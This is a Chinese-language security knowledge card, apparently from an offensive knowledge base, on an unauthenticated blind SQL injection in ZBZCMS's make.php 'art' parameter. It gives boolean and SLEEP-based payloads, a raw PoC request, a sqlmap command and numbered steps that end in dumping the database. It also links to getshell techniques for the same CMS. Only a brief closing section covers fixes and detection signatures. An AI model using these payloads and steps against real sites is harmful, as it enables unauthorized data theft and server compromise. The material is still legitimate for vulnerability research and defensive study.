---
id: web-generic-sqli-zbzcms-make-php-art-id-blind-injection
title: ZBZCMS make.php art 参数直接拼接数字型 SQL：sqlmap 实测布尔与时间盲注（t/php/art 三参路由，$art 进 WHERE id）
type: scenario
domain: web
path: web/generic/sqli
technique: zbzcms-make-php-art-id-blind-sqli
aliases:
- ZBZCMS make.php 注入
- ZBZCMS art 盲注
- make.php art 时间盲注
- ZBZCMS SQL 注入
tags:
- php
- cms
- zbzcms
- sqli
- blind
- time-based
- unauth
- source-audit
cve: []
severity: high
confidence: high
status: draft
created: '2026-11-16'
updated: '2026-11-16'
---

## 一句话结论

ZBZCMS 的 `/cms/cms/include/make.php` 在同时传入 `t`、`php`、`art` 时，把 GET `art` 直接拼进 `select tid from art where id=<art>` 等数字上下文的 SQL 中（无引号、无 intval/转义），可用布尔盲注与时间盲注拖库；原文用 sqlmap 以 `-p art` 实测确认 `MySQL >= 5.0.12 AND time-based blind (query SLEEP)` 与 `AND boolean-based blind` 两类注入。

## 原理

- **拼接点**：`make.php` 顶部 `$t=$_GET['t']`；当 `isset($_GET['php']) && isset($_GET['art'])` 时执行 `$tid=$c_sql->select("select tid from art where id=".$_GET['art']);`，随后 `$type_dq` 等查询同样带 `.$_GET['art']`。`art` 位于 `id=` 后的数字上下文，未经 `intval`/引号/参数化，直接进入 SQL 解析。
- **为什么是盲注**：页面把结果用于生成栏目页/详情页，不回显查询字段；条件真假只影响后续模板生成内容或响应时间，因此需要布尔盲注（观察页面差异）或时间盲注（`SLEEP`）。
- **时间盲注**：`art=2 AND (SELECT 9983 FROM (SELECT(SLEEP(5)))tyoE)` 使响应固定延迟约 5 秒；布尔盲注用 `art=2 AND 3937=3937` 与 `art=2 AND 3937=3936` 对比页面差异。
- **路由前提**：该分支要求 `php` 与 `art` 同时存在（`case 'if'` 外层 else-if 结构），`t` 参与后续模板路径，原文按 `make.php?t=1&php=2&art=2` 访问即可命中。
- **与同 CMS 其它注入点的关系**：ajax.php 的 `run=ad`/`run=dj` 走联合注入回显（document.write），本卡是 make.php 的盲注点，输出信道与参数都不同。

## 触发条件

- 目标为 ZBZCMS（原文环境 PHP 5.4.45 + MySQL >= 5.0.12，Apache 2.0 Handler）。
- `make.php` 可直接访问且同时携带 `php`、`art` 参数；无 WAF 拦截 SQL 关键字。
- 需要盲注数据信道：时间盲注要求 `SLEEP` 未被禁用；布尔盲注要求真假条件在响应中有可区分差异。

## 利用步骤

1. 访问基线：`GET /cms/cms/include/make.php?t=1&php=2&art=2` 记录正常响应。
2. 布尔判断：`art=2 AND 3937=3937` 与 `art=2 AND 3937=3936` 对比响应差异。
3. 时间判断：`art=2 AND (SELECT 3826 FROM (SELECT(SLEEP(5)))Trx)` 观察约 5 秒延迟。
4. 用 sqlmap 复现：`sqlmap -u "http://target/cms/cms/include/make.php?t=1&php=2&art=2" -p art`，确认 boolean-based blind 与 time-based blind 后拖库。
5. 视需要转其余 ZBZCMS 注入点（ajax.php run=ad 联合回显）加速取数。

## PoC

```text
GET /cms/cms/include/make.php?t=1&php=2&art=2 AND (SELECT 3826 FROM (SELECT(SLEEP(5)))Trx) HTTP/1.1
Host: target

sqlmap -u "http://target/cms/cms/include/make.php?t=1&php=2&art=2" -p art
```

说明：原文以 sqlmap 输出确认注入类型（time-based blind、boolean-based blind），未展示完整拖库结果；PoC 为原文命令还原，未在本机复跑。

## 变体与关联

- 同 CMS 的联合注入回显点（ajax.php run=ad 9 列、run=dj 1 列、caiji.php lanmu 时间盲注）见 [[web-generic-sqli-zbzcms-caiji-ajax-id-multi-point-injection]]。
- 通用盲注技巧：布尔/时间盲注与 sqlmap 自动化见 [[web-generic-sqli-blind-time-based-optimization]] 等基础卡。
- 同 CMS 的未授权文件写入/上传可直接 getshell，见 [[web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write]]、[[web-generic-file-upload-zbzcms-three-unauth-upload-php-webshell]]。

## 检测与防御

- 修复：所有 SQL 使用参数化/预编译，数字参数 `intval` 强转；`make.php` 增加鉴权与参数白名单。
- 检测：请求 `art`/`t`/`php` 参数出现 `SLEEP(`、`AND 1=1`、`BENCHMARK(` 等特征；同一 IP 高频访问 make.php；sqlmap 默认 UA 与请求模式。
- 防御：WAF 拦截 SQL 关键字与延迟函数；数据库账号最小权限；关闭详细错误。
